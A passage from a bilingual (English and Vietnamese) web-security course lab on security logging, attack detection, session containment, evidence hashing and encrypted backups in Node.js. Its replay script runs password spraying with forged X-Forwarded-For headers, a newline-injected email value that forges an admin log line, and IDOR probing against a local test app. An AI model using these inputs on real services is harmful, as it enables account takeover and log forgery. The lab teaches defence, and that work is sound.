  const body = Buffer.concat([cipher.update(bytes), cipher.final()]);
  const packed = Buffer.concat([iv, cipher.getAuthTag(), body]);
  writeFileSync(file, packed, { flag: 'wx' });
  return { file, sha256: sha(packed) };
}

export function restoreDrill(file, sha256, key, dir, now) {
  const reasons = [];
  const out = join(dir, 'restore-' + randomUUID() + '.db');
  let db;
  try {
    const packed = readFileSync(file);
    if (sha(packed) !== sha256) return { ok: false, reasons: ['hash mismatch'] };
    const decipher = createDecipheriv('aes-256-gcm', key, packed.subarray(0, 12), { authTagLength: 16 });
    decipher.setAuthTag(packed.subarray(12, 28));
    writeFileSync(out, Buffer.concat([decipher.update(packed.subarray(28)), decipher.final()]));
    db = new DatabaseSync(out);
    const one = (sql) =&gt; Object.values(db.prepare(sql).get())[0];
    if (one('PRAGMA integrity_check') !== 'ok') reasons.push('integrity check failed');
    const newest = one('SELECT max(created_at) FROM bookings');
    if (!newest || now - newest &gt; 24 * 3600_000) reasons.push('older than RPO 24h');
    if (one('SELECT count(*) FROM bookings WHERE user_id NOT IN (SELECT id FROM users)') &gt; 0)
      reasons.push('bookings without a user');
  } catch (err) {
    reasons.push('cannot restore: ' + err.message);
  } finally {
    db?.close();
    rmSync(out, { force: true });
  }
  return { ok: reasons.length === 0, reasons };
}</code></pre>
<p>Grader result:</p>
<div class="out">PASS C1 log has no secrets
PASS C2 one JSON line per event
PASS C3 request id and client IP cannot be forged
PASS C4 three attacks, one alert each
PASS C5 normal traffic raises nothing
PASS C6 containment kills every session of that user only
PASS C7 evidence tampering is detected
PASS C8 backups are versioned and encrypted
PASS C9 restore drill rejects bad backups
SCORE 9/9 (+1 point for your incident report)</div>
<p>The same attack against the fixed version:</p>
<div class="out">--- app log ---
{"event":"login","status":200,"requestId":"994701b8…","ip":"198.51.100.20","actorId":"u1","account":"3b3fea8a95ae","method":"POST","path":"/login"}
{"event":"login","status":401,"requestId":"6acacc1d…","ip":"203.0.113.7","account":"3b3fea8a95ae","method":"POST","path":"/login"}
{"event":"login","status":401,"requestId":"425dc5c7…","ip":"203.0.113.7","account":"e74ec3adb85d","method":"POST","path":"/login"}
{"event":"login","status":401,"requestId":"f0712f9c…","ip":"203.0.113.7","account":"514b23389e64","method":"POST","path":"/login"}
{"event":"login","status":401,"requestId":"b736e8fe…","ip":"203.0.113.7","account":"ea99f099ace0","method":"POST","path":"/login"}
{"event":"login","status":401,"requestId":"8a1b175b…","ip":"203.0.113.7","account":"2afc8515e70e","method":"POST","path":"/login"}
{"event":"login","status":401,"requestId":"142a4d90…","ip":"203.0.113.7","account":"b30d0bc0a374","method":"POST","path":"/login"}
{"event":"login","status":200,"requestId":"7548164e…","ip":"203.0.113.7","actorId":"u2","account":"6cfb08d655a9","method":"POST","path":"/login"}
{"event":"authz","status":403,"requestId":"e0bbdeb9…","ip":"203.0.113.7","actorId":"u2","method":"GET","path":"/api/bookings/b1"}
{"event":"authz","status":403,"requestId":"2c92f73e…","ip":"203.0.113.7","actorId":"u2","method":"GET","path":"/api/bookings/b3"}
{"event":"authz","status":403,"requestId":"80953081…","ip":"203.0.113.7","actorId":"u2","method":"GET","path":"/api/bookings/b4"}
--- alerts ---
detect() run at (UTC): 2026-12-05T20:45:37.177Z
HIGH PASSWORD_SPRAYING actor=203.0.113.7
CRITICAL SUCCESS_AFTER_FAILURES actor=203.0.113.7
HIGH AUTHZ_PROBING actor=u2
--- containment of u2 ---
contain() called at (UTC): 2026-12-05T20:45:37.177Z
stolen token after contain(): 401
thief logs in again: 401
healthy user an: 200
--- evidence ---
file: evidence-2026-12-05T20-45-37-219Z.log
SHA-256: 6790017d7eadd5202c3700557a0c23921d69bbd16fc813978a7b83e9a5aa9c63</div>
<p>Why it is written this way:</p>
<ul>
<li>Log: only listed fields are written. The forged line is now just an ordinary 401 request whose email became an HMAC.</li>
<li>The key <code>lab-only-key</code> only lets the lab run. In a real project read it from the environment and <em>refuse to start</em> without it.</li>
<li><code>detect</code> favours readability and rescans the array for every event; large volumes need windowed counters.</li>
<li>Containment does three things: <code>locked</code> blocks both tokens and new logins, <code>sv += 1</code> kills old tokens for good, and <code>passwordResetRequired</code> records that the password is exposed. The lab has no password reset route, so nothing reads that flag: the operator must reset the password and only then unlock. A real project should have code that refuses login for as long as the flag is set. If you unlock without changing the password, the thief can log in again at once.
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Lock + bump sv</span><span class="lz-d">Old tokens 401, new logins 401.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Reset the password</span><span class="lz-d">Through a channel that verifies the real owner.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Unlock</span><span class="lz-d">The old password is useless, old tokens still 401.</span></div>
</div></li>
<li><code>VACUUM INTO</code> creates a temporary plain copy in the backup folder, removed right after reading. If the process dies in between, it may remain: a real project should use a separate restricted temp folder and clean it at start.</li>
<li>Comparing <code>sha256</code> only means something when that value is stored apart from the file.</li>
<li>With PostgreSQL, replace the two backup functions with <code>pg_dump</code>/<code>pg_restore</code> as in Lesson 9.4; the data questions stay the same.</li>
</ul>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>01-incident-night.mjs my-app.mjs</code> and point at the forged line, the invented IPs and the leaked passwords.</li>
<li>Fix only <code>toLogLine</code> in <code>my-app.mjs</code> (add <code>import { createHmac } from 'node:crypto'</code>), then run the grader.</li>
<li>Fix <code>contain</code> and <code>sessionValid</code>, run both scripts.</li>
<li>Once your <code>detect</code> passes, lower the spraying threshold from 5 to 3 and see which check turns red.</li>
</ol><p><strong>Done when:</strong> after step 2 you see <code>SCORE 3/9</code>; after step 3 the line <code>stolen token after contain():</code> shows <code>401</code> and C6 passes; in step 4 C5 becomes <code>FAIL</code> with <code>false positive</code>.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Allowlist</span><span class="v">Only what is listed gets written or accepted.</span></div>
<div class="kv"><span class="k">Request ID</span><span class="v">An identifier attached to every log line of one request.</span></div>
<div class="kv"><span class="k">Password spraying</span><span class="v">One password tried across many accounts.</span></div>
<div class="kv"><span class="k">Containment</span><span class="v">Stopping ongoing damage with the narrowest action that works.</span></div>
<div class="kv"><span class="k">Session version</span><span class="v">When bumped, every token carrying the old number is refused.</span></div>
<div class="kv"><span class="k">Restore drill</span><span class="v">A trial restore into a separate place followed by data checks.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Log only allowed fields, one event per JSON line.</li>
<li>Trust only headers set by your own proxy.</li>
<li>Detect by counting different things in a time window, and always test normal traffic too.</li>
<li>After containment, test the old token again.</li>
<li>Evidence needs a hash stored somewhere else.</li>
<li>Trust a backup only after restoring it and questioning the data.</li>
</ul>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-9-1-log">
  <span class="lc-ico">🧾</span>
  <span class="lc-body"><span class="lc-title">Lesson 9.1 — Security logging</span><span class="lc-sub">Review allowlists, redaction and request IDs.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">
  <span class="lc-ico">📡</span>
  <span class="lc-body"><span class="lc-title">Lesson 9.2 — Detecting attacks</span><span class="lc-sub">Review sliding windows and alert design.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">
  <span class="lc-ico">🚒</span>
  <span class="lc-body"><span class="lc-title">Lesson 9.3 — Incident response</span><span class="lc-sub">Review evidence, containment and rotation.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">
  <span class="lc-ico">💾</span>
  <span class="lc-body"><span class="lc-title">Lesson 9.4 — Backups</span><span class="lc-sub">Review 3-2-1 and restore drills.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Logging Cheat Sheet</span><span class="lc-sub">What to log and what to keep out.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/sqlite.html" target="_blank" rel="noopener">
  <span class="lc-ico">🗄️</span>
  <span class="lc-body"><span class="lc-title">Node.js — node:sqlite</span><span class="lc-sub">Official reference for the database used in the lab.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/crypto.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Node.js — node:crypto</span><span class="lc-sub">HMAC, SHA-256 and AES-256-GCM.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 9 · Bài 9.5 · Lab &amp; Mốc dự án 9</span>
<h2>Một đêm bị tấn công: bạn chỉ xử lý được thứ đã chuẩn bị từ trước</h2>
<p class="lead">Lab này gộp bốn bài của Chương 9: ghi log sạch (9.1), phát hiện tấn công (9.2), ứng phó (9.3) và sao lưu (9.4). Bạn nhận một app thử cố ý làm sai cả bốn mảng, sửa một tệp duy nhất, và máy chấm cho điểm. Xong lab, bạn áp đúng các bước đó vào dự án của mình (Mốc dự án 9).</p>

<h3>1. Bối cảnh và đề bài</h3>
<p>Liên tưởng: <strong>diễn tập chữa cháy</strong>. Chuông báo, bình chữa cháy, lối thoát và giấy tờ cất nơi khác phải có <em>trước</em> khi cháy. Trong phần mềm đó là log, cảnh báo, cách thu hồi phiên và bản sao lưu.</p>
<p>Tình huống như việc thật: bạn đang OJT (thực tập), được giao trông một API đặt phòng lab. Sáng thứ Hai có người báo "tài khoản của em có hoạt động lạ". Bạn mở log và thấy: mật khẩu nằm chữ thường trong log, IP nào cũng đáng ngờ, không có cảnh báo nào, bấm "khoá" rồi mà kẻ trộm vẫn gọi API được, và bản sao lưu chỉ có một tệp <code>latest.db</code>. Đề bài: sửa để đêm sau chuyện này không lặp lại.</p>
<div class="callout danger"><strong>Luật đạo đức:</strong> mọi đòn tấn công trong lab chỉ chạy trên app thử do chính script dựng ở <code>127.0.0.1</code>. Không chạy rải mật khẩu hay dò đường dẫn vào máy chủ của trường, công ty hay người khác khi chưa có phép bằng văn bản. Mọi tài khoản và địa chỉ IP trong lab đều là giả.</div>
<p>Kịch bản tấn công mà script sẽ diễn lại:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Rải mật khẩu</span><span class="lz-d">Password spraying: thử <strong>một</strong> mật khẩu phổ biến lên nhiều tài khoản, kèm header IP giả.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Chèn dòng log giả</span><span class="lz-d">Nhét ký tự xuống dòng vào ô email để log trông như admin vừa đăng nhập.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Trúng một tài khoản</span><span class="lz-d">Tài khoản binh dùng mật khẩu yếu: đăng nhập 200.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Dò đơn của người khác</span><span class="lz-d">IDOR (đổi id để đọc dữ liệu người khác): ba lần bị 403.</span></div>
</div>
<p>Vì sao đáng tập: các vụ thật bạn đã gặp trong chương này đều gãy ở đúng một mắt trong chuỗi phát hiện – ứng phó – khôi phục.</p>
<ul>
<li><strong>Facebook, 2019:</strong> công bố mật khẩu người dùng từng bị lưu dạng đọc được trong log nội bộ. Phòng: chỉ ghi trường cho phép (Bài 9.1).</li>
<li><strong>Target, 2013:</strong> công cụ bảo mật đã bắn cảnh báo nhưng không được xử lý kịp. Phòng: ít cảnh báo, rõ mức độ (Bài 9.2).</li>
<li><strong>Cloudflare, 11/2023:</strong> kẻ tấn công dùng token và tài khoản dịch vụ chưa xoay sau vụ Okta. Phòng: thu hồi cho hết, rồi thử lại khoá cũ (Bài 9.3).</li>
<li><strong>GitLab, 01/2017:</strong> xoá nhầm database, nhiều đường sao lưu đều hổng. Phòng: diễn tập khôi phục (Bài 9.4).</li>
</ul>
<div class="note-ct">Từ một dự án sinh viên thật (15/11/2026): đổi mật khẩu đã tăng <code>roleVersion</code> (số phiên bản của phiên đăng nhập) trong CSDL, nhưng các chỗ kiểm token REST không so số đó, nên token cũ vẫn gọi API được và còn được gia hạn. Cách sửa là kiểm số phiên bản trên mọi đường, trả <code>401 SESSION_REVOKED</code>, kèm test. Nhiệm vụ C6 của lab dựng lại đúng kiểu lỗi này.</div>
<p>Bản đồ lab: mỗi mảng ứng với một bài và vài ca chấm (C1…C9). Cả chương thuộc mục <strong>A09:2025 Security Logging and Alerting Failures</strong> (lỗi ghi log và cảnh báo bảo mật) của OWASP Top 10; phần cách ly và sao lưu là kỹ năng ứng phó đi kèm.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">9.1 · Ghi log</span><span class="lz-v">C1 không lộ bí mật · C2 một sự kiện một dòng JSON · C3 không cho client tự chọn request ID và IP</span></div>
<div class="lz-layer"><span class="lz-k">9.2 · Phát hiện</span><span class="lz-v">C4 bắt ba kiểu tấn công · C5 không báo giả</span></div>
<div class="lz-layer"><span class="lz-k">9.3 · Ứng phó</span><span class="lz-v">C6 cách ly giết mọi phiên của đúng một người và chặn đăng nhập mới khi đang khoá · C7 phát hiện bằng chứng bị sửa</span></div>
<div class="lz-layer"><span class="lz-k">9.4 · Sao lưu</span><span class="lz-v">C8 có phiên bản, có mã hoá · C9 diễn tập khôi phục loại được bản hỏng</span></div>
</div>

<h3>2. Chuẩn bị</h3>
<p>Cần Node 22.13 trở lên (bản 22.5–22.12 phải thêm cờ <code>--experimental-sqlite</code>). Không cài gói nào. Nếu thấy dòng <code>ExperimentalWarning</code> về SQLite thì đó là bình thường. Tạo thư mục <code>chay/sec-9-5-lab/</code>, trong đó có năm tệp:</p>
<table>
<thead><tr><th>Tệp</th><th>Lấy từ đâu</th><th>Có sửa không</th></tr></thead>
<tbody>
<tr><td><code>server.mjs</code></td><td>Chép từ mục 3</td><td>Không</td></tr>
<tr><td><code>app-starter.mjs</code></td><td>Chép từ mục 3</td><td>Không (giữ làm bản gốc)</td></tr>
<tr><td><code>01-incident-night.mjs</code></td><td>Chép từ mục 3</td><td>Không</td></tr>
<tr><td><code>02-grade.mjs</code></td><td>Chép từ mục 5</td><td>Không</td></tr>
<tr><td><code>my-app.mjs</code></td><td>Chép nguyên <code>app-starter.mjs</code> (lệnh <code>cp</code> bên dưới)</td><td><strong>Có — tệp duy nhất bạn sửa</strong></td></tr>
</tbody>
</table>
<p>Mục 7 dùng thêm một tệp tuỳ chọn, <code>03-half-fix.mjs</code>; cách chạy nó ghi ngay tại mục đó. Các cổng dùng: 18550, 18552.</p>
<pre><code class="language-bash">cd chay/sec-9-5-lab
cp app-starter.mjs my-app.mjs
node 01-incident-night.mjs my-app.mjs
node 02-grade.mjs my-app.mjs</code></pre>
<p>Trên Windows PowerShell, <code>cp</code> cũng chạy được. Vài cú pháp JavaScript có trong mã, mỗi thứ một ví dụ ngắn:</p>
<ul>
<li><code>await import(url)</code>: nạp một tệp mã lúc đang chạy, nhờ vậy máy chấm nhận tên tệp của bạn từ dòng lệnh (<code>process.argv[2]</code>).</li>
<li><code>for await (const chunk of req) raw += chunk;</code>: đọc thân request theo từng mẩu.</li>
<li><code>{ ...(token &amp;&amp; { authorization: 'x' }) }</code>: chỉ thêm trường khi <code>token</code> có giá trị.</li>
<li><code>user?.name</code> và <code>db?.close()</code>: nếu bên trái rỗng thì bỏ qua, không ném lỗi.</li>
<li><code>[&#92;p{Cc}]</code> trong regex có cờ <code>u</code>: mọi ký tự điều khiển (xuống dòng, mã màu terminal…).</li>
<li><code>writeFileSync(file, data, { flag: 'wx' })</code>: chỉ tạo mới, tệp đã có thì báo lỗi.</li>
</ul>

<h3>3. Mã khởi đầu (chạy được, nhưng sai)</h3>
<p><code>server.mjs</code> là phần khung: một API nhỏ có <code>/login</code> và <code>/api/bookings/:id</code>. Nó gọi các hàm của bạn để tạo request ID, lấy IP, viết log và kiểm phiên. <code>/login</code> từ chối (401, vẫn ghi log) khi <code>user.locked</code> là <code>true</code>, kể cả khi mật khẩu đúng. Hàm <code>call</code> trong khung đóng vai <strong>reverse proxy</strong> (máy đứng trước app, như nginx): nó kết nối từ <code>127.0.0.1</code> và đặt header <code>X-Real-IP</code> là IP "thật" của khách. Khung được làm gọn cho lab (dữ liệu trong RAM, không TLS, không giới hạn tốc độ, JSON sai là lỗi) — đừng chép nó lên production.</p>
<pre><code class="language-javascript">import http from 'node:http';
import { createHmac, randomBytes, scryptSync, timingSafeEqual } from 'node:crypto';

const KEY = randomBytes(32);
const sign = (data) =&gt; createHmac('sha256', KEY).update(data).digest('base64url');
const hash = (password, salt) =&gt; scryptSync(password, salt, 32);
const same = (a, b) =&gt; a.length === b.length &amp;&amp; timingSafeEqual(a, b);

export function makeDb() {
  const user = (id, email, password) =&gt; {
    const salt = randomBytes(16);
    return { id, email, salt, hash: hash(password, salt), sv: 1, locked: false };
  };
  return {
    users: [user('u1', 'an@lab.test', 'An-Dung-Mat-Khau-9'), user('u2', 'binh@lab.test', 'Xuan2026!')],
    bookings: { b1: 'u1', b2: 'u2', b3: 'u1', b4: 'u1', b5: 'u1' },
  };
}

function readToken(req) {
  const [body, mac] = (req.headers.authorization ?? '').replace('Bearer ', '').split('.');
  if (!mac || !same(Buffer.from(mac), Buffer.from(sign(body)))) return null;
  return JSON.parse(Buffer.from(body, 'base64url'));
}

export async function startApp(impl, db, lines, port) {
  const server = http.createServer(async (req, res) =&gt; {
    let raw = '';
    for await (const chunk of req) raw += chunk;
    const body = raw ? JSON.parse(raw) : {};
    const url = new URL(req.url, 'http://lab');
    const entry = {
      ts: new Date().toISOString(), requestId: impl.requestId(req), ip: impl.clientIp(req),
      method: req.method, url: req.url, headers: req.headers, body,
    };
    const reply = (status, data, event, extra = {}) =&gt; {
      lines.push(impl.toLogLine({ ...entry, ...extra, event, status }));
      res.writeHead(status, { 'content-type': 'application/json', 'x-request-id': entry.requestId });
      res.end(JSON.stringify(data));
    };
    if (url.pathname === '/login') {
      const email = String(body.email ?? '');
      const user = db.users.find((u) =&gt; u.email === email);
      if (!user || !same(user.hash, hash(String(body.password ?? ''), user.salt)) || user.locked)
        return reply(401, { error: 'bad credentials' }, 'login', { email });
      const data = Buffer.from(JSON.stringify({ uid: user.id, sv: user.sv })).toString('base64url');
      return reply(200, { token: data + '.' + sign(data) }, 'login', { email, actorId: user.id });
    }
    const token = readToken(req);
    const user = token &amp;&amp; db.users.find((u) =&gt; u.id === token.uid);
    if (!user || !impl.sessionValid(user, token)) return reply(401, { error: 'no session' }, 'auth');
    const id = url.pathname.split('/').pop();
    if (db.bookings[id] !== user.id) return reply(403, { error: 'forbidden' }, 'authz', { actorId: user.id });
    return reply(200, { id, owner: user.id }, 'read', { actorId: user.id });
  });
  await new Promise((ok) =&gt; server.listen(port, '127.0.0.1', ok));
  const call = async (path, { ip = '203.0.113.7', token, body, headers = {} } = {}) =&gt; {
    const res = await fetch('http://127.0.0.1:' + port + path, {
      method: body ? 'POST' : 'GET',
      headers: { 'x-real-ip': ip, ...(token &amp;&amp; { authorization: 'Bearer ' + token }), ...headers },
      body: body &amp;&amp; JSON.stringify(body),
    });
    return { status: res.status, ...(await res.json()) };
  };
  return { call, close: () =&gt; server.close() };
}</code></pre>
<p>Tệp bạn sẽ sửa:</p>
<pre><code class="language-javascript">import { copyFileSync, statSync } from 'node:fs';
import { join } from 'node:path';

export const requestId = (req) =&gt; req.headers['x-request-id'] || String(Date.now());

export const clientIp = (req) =&gt;
  (req.headers['x-forwarded-for'] || req.socket.remoteAddress).split(',')[0];

export const toLogLine = (e) =&gt;
  &#96;[&#36;{e.status}] &#36;{e.event} ip=&#36;{e.ip} user=&#36;{e.email ?? e.actorId} url=&#36;{e.url} &#96; +
  &#96;auth=&#36;{e.headers.authorization ?? '-'} body=&#36;{e.body.password ?? '-'}&#96;;

export const sessionValid = (user, token) =&gt; true;

export const contain = (user) =&gt; {
  user.passwordResetRequired = true;
};

export const detect = (events) =&gt; [];

export const sealEvidence = (lines) =&gt; ({ data: lines.join('&#92;n'), sha256: '' });

export const verifyEvidence = (data, sha256) =&gt; true;

export function backupDb(db, dir, key, now) {
  const file = join(dir, 'latest.db');
  copyFileSync(db.prepare('PRAGMA database_list').get().file, file);
  return { file, sha256: '' };
}

export function restoreDrill(file, sha256, key, dir, now) {
  return { ok: statSync(file).size &gt; 0, reasons: [] };
}</code></pre>
<p>Script diễn lại đêm bị tấn công. Khi <em>in ra màn hình</em>, nó bỏ trường <code>ts</code> và cắt ngắn <code>requestId</code>, token cho dễ đọc. Sau đó nó cách ly binh ngay trên app vừa bị tấn công, in giờ UTC, thử lại, rồi đưa log <em>nguyên vẹn</em> qua hàm <code>sealEvidence</code> của bạn và ghi ra tệp <code>evidence-&lt;giờ&gt;.log</code> trong thư mục đang đứng (mỗi lần chạy một tệp mới, không ghi đè). Đừng commit các tệp này; tệp sinh bởi bản khởi đầu còn chứa mật khẩu giả ở dạng đọc được.</p>
<pre><code class="language-javascript">import { writeFileSync } from 'node:fs';
import { pathToFileURL } from 'node:url';
import { resolve } from 'node:path';
import { makeDb, startApp } from './server.mjs';

const impl = await import(pathToFileURL(resolve(process.argv[2])));
const lines = [];
const db = makeDb();
const app = await startApp(impl, db, lines, 18550);
try {
  const an = await app.call('/login', { ip: '198.51.100.20', body: { email: 'an@lab.test', password: 'An-Dung-Mat-Khau-9' } });
  for (const name of ['an', 'chi', 'dung', 'giang', 'hoa'])
    await app.call('/login', { body: { email: name + '@lab.test', password: 'Xuan2026!' }, headers: { 'x-forwarded-for': '10.9.9.' + name.length } });
  await app.call('/login', { body: { email: 'x@lab.test&#92;n[200] login ip=10.0.0.1 user=admin', password: 'x' } });
  const thief = await app.call('/login?utm=mail&amp;reset_token=rst_CANARY42', { body: { email: 'binh@lab.test', password: 'Xuan2026!' } });
  for (const id of ['b1', 'b3', 'b4']) await app.call('/api/bookings/' + id, { token: thief.token });

  console.log('--- app log ---');
  const shown = lines.join('&#92;n').replaceAll(thief.token, thief.token.slice(0, 12) + '…').replaceAll(an.token, an.token.slice(0, 12) + '…');
  console.log(shown.replace(/"ts":"[^"]+",/g, '').replace(/"requestId":"(&#92;w{8})[&#92;w-]+"/g, '"requestId":"$1…"'));

  const events = lines.flatMap((l) =&gt; {
    try { const e = JSON.parse(l); return [{ ...e, t: Date.parse(e.ts) }]; } catch { return []; }
  });
  console.log('--- alerts ---');
  console.log('detect() run at (UTC):', new Date().toISOString());
  const alerts = impl.detect(events);
  for (const a of alerts) console.log(a.severity, a.rule, 'actor=' + a.actor);
  if (!alerts.length) console.log('(nothing)');

  console.log('--- containment of u2 ---');
  console.log('contain() called at (UTC):', new Date().toISOString());
  impl.contain(db.users[1]);
  console.log('stolen token after contain():', (await app.call('/api/bookings/b2', { token: thief.token })).status);
  console.log('thief logs in again:', (await app.call('/login', { body: { email: 'binh@lab.test', password: 'Xuan2026!' } })).status);
  console.log('healthy user an:', (await app.call('/api/bookings/b1', { ip: '198.51.100.20', token: an.token })).status);

  console.log('--- evidence ---');
  const sealed = impl.sealEvidence(lines);
  const file = 'evidence-' + new Date().toISOString().replace(/[:.]/g, '-') + '.log';
  writeFileSync(file, sealed.data, { flag: 'wx' });
  console.log('file:', file);
  console.log('SHA-256:', sealed.sha256 || '(empty)');
} finally { app.close(); }</code></pre>
<p>Chạy với bản khởi đầu:</p>
<div class="out">--- app log ---
[200] login ip=127.0.0.1 user=an@lab.test url=/login auth=- body=An-Dung-Mat-Khau-9
[401] login ip=10.9.9.2 user=an@lab.test url=/login auth=- body=Xuan2026!
[401] login ip=10.9.9.3 user=chi@lab.test url=/login auth=- body=Xuan2026!
[401] login ip=10.9.9.4 user=dung@lab.test url=/login auth=- body=Xuan2026!
[401] login ip=10.9.9.5 user=giang@lab.test url=/login auth=- body=Xuan2026!
[401] login ip=10.9.9.3 user=hoa@lab.test url=/login auth=- body=Xuan2026!
[401] login ip=127.0.0.1 user=x@lab.test
[200] login ip=10.0.0.1 user=admin url=/login auth=- body=x
[200] login ip=127.0.0.1 user=binh@lab.test url=/login?utm=mail&amp;reset_token=rst_CANARY42 auth=- body=Xuan2026!
[403] authz ip=127.0.0.1 user=u2 url=/api/bookings/b1 auth=Bearer eyJ1aWQiOiJ1… body=-
[403] authz ip=127.0.0.1 user=u2 url=/api/bookings/b3 auth=Bearer eyJ1aWQiOiJ1… body=-
[403] authz ip=127.0.0.1 user=u2 url=/api/bookings/b4 auth=Bearer eyJ1aWQiOiJ1… body=-
--- alerts ---
detect() run at (UTC): 2026-12-05T20:45:36.833Z
(nothing)
--- containment of u2 ---
contain() called at (UTC): 2026-12-05T20:45:36.833Z
stolen token after contain(): 200
thief logs in again: 200
healthy user an: 200
--- evidence ---
file: evidence-2026-12-05T20-45-36-876Z.log
SHA-256: (empty)</div>
<p>Đọc log như một điều tra viên:</p>
<ul>
<li>Mật khẩu của an và binh nằm nguyên trong log. Ai đọc được log là đăng nhập được.</li>
<li><code>ip=10.9.9.x</code> là số kẻ tấn công tự bịa qua <code>X-Forwarded-For</code>; <code>ip=127.0.0.1</code> là IP của proxy, không phải của khách.</li>
<li>Dòng <code>[200] login ip=10.0.0.1 user=admin</code> <strong>không hề xảy ra</strong>: nó do ký tự xuống dòng trong ô email tạo ra.</li>
<li>Không có cảnh báo; sau khi "cách ly", token bị trộm vẫn trả 200 và kẻ trộm đăng nhập lại cũng được 200.</li>
<li>Bằng chứng không có mã băm: <code>SHA-256: (empty)</code>.</li>
</ul>

<h3>4. Yêu cầu (đánh số)</h3>
<ol>
<li><strong>Log (C1, C2):</strong> <code>toLogLine(e)</code> trả đúng một dòng JSON có <code>status</code>. Đầu vào <code>e</code> gồm <code>ts, event, status, requestId, ip, method, url, headers, body</code>, đôi khi có <code>email</code>, <code>actorId</code>. Chỉ ghi trường cho phép (allowlist — danh sách cho phép). Không ghi mật khẩu, OTP, token, cookie, query string, email thô. Muốn gom theo tài khoản thì ghi trường <code>account</code> là HMAC (mã băm có khoá) của email.</li>
<li><strong>Nguồn tin cậy (C3):</strong> chỉ nhận <code>X-Request-Id</code> và <code>X-Real-IP</code> khi kết nối đến từ proxy tin cậy (<code>127.0.0.1</code> trong lab). Request ID phải khớp mẫu có giới hạn độ dài; không thì tự sinh. Không bao giờ đọc <code>X-Forwarded-For</code>.</li>
<li><strong>Phát hiện (C4, C5):</strong> <code>detect(events)</code> nhận mảng đã xếp theo thời gian <code>t</code> (mili giây), trả mảng <code>{ rule, severity, actor }</code>, mỗi cặp luật–tác nhân chỉ một lần, theo bảng dưới.</li>
<li><strong>Cách ly (C6):</strong> <code>contain(user)</code> và <code>sessionValid(user, token)</code> làm cho mọi token cũ của người đó chết, kể cả khi sau này mở khoá; trong lúc khoá, đăng nhập mới phải nhận 401; người khác không bị ảnh hưởng. Phải <strong>đặt lại mật khẩu trước khi mở khoá</strong>, vì kẻ trộm vẫn biết mật khẩu cũ. <code>user</code> có <code>locked</code>, <code>sv</code> (session version — số phiên bản phiên); <code>token</code> có <code>uid</code>, <code>sv</code>.</li>
<li><strong>Bằng chứng (C7):</strong> <code>sealEvidence(lines)</code> trả <code>{ data, sha256 }</code>; <code>verifyEvidence(data, sha256)</code> trả <code>true/false</code>. SHA-256 là "dấu vân tay" của dữ liệu: đổi một ký tự là khác.</li>
<li><strong>Sao lưu (C8):</strong> <code>backupDb(db, dir, key, now)</code> tạo tệp mới theo thời gian, mã hoá AES-256-GCM bằng <code>key</code> 32 byte, trả <code>{ file, sha256 }</code>.</li>
<li><strong>Khôi phục thử (C9):</strong> <code>restoreDrill(file, sha256, key, dir, now)</code> trả <code>{ ok, reasons }</code>. Loại bản: sai hash, bị cụt, đơn mới nhất cũ hơn 24 giờ (RPO — mức dữ liệu tối đa chấp nhận mất), có đơn mồ côi. Bảng: <code>users(id, email)</code>, <code>bookings(user_id, created_at)</code> với <code>created_at</code> tính bằng mili giây.</li>
<li><strong>Báo cáo sự cố:</strong> một trang theo mẫu ở mục 8 (chấm tay).</li>
</ol>
<table>
<thead><tr><th>Luật</th><th>Khi nào nổ</th><th>Mức</th><th>actor</th></tr></thead>
<tbody>
<tr><td><code>PASSWORD_SPRAYING</code></td><td>Một IP đăng nhập sai (401) trên từ 5 <code>account</code> khác nhau trong 60 giây</td><td>HIGH</td><td>IP</td></tr>
<tr><td><code>AUTHZ_PROBING</code></td><td>Một <code>actorId</code> bị 403 trên từ 3 <code>path</code> khác nhau trong 60 giây</td><td>HIGH</td><td>actorId</td></tr>
<tr><td><code>SUCCESS_AFTER_FAILURES</code></td><td>Đăng nhập 200 từ IP đã sai trên từ 5 tài khoản trong 5 phút</td><td>CRITICAL</td><td>IP</td></tr>
</tbody>
</table>
<p>Ngưỡng trên là chọn cho lab, không phải chuẩn ngành. Bài 9.2 tương quan sai–đúng theo cùng IP <em>và</em> tài khoản (kiểu brute force); ở đây dùng biến thể cho rải mật khẩu, vì tài khoản bị trúng thường chỉ bị thử một lần. <strong>Nếu cả trường dùng chung một IP thì sao?</strong> Đó là lý do có ca C5: vài bạn gõ nhầm không được làm chuông reo.</p>

<h3>5. Máy chấm</h3>
<p>Máy chấm gọi thẳng hàm của bạn với dữ liệu "chim mồi" (chuỗi <code>CANARY</code> không được phép lọt ra log), dựng app ở cổng 18552 để thử phiên, và tạo database tạm trong thư mục tạm của hệ điều hành rồi tự xoá. <code>assert</code> là lệnh khẳng định: sai thì ném lỗi, ca đó thành FAIL.</p>
<pre><code class="language-javascript">import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { randomBytes } from 'node:crypto';
import { pathToFileURL } from 'node:url';
import { DatabaseSync } from 'node:sqlite';
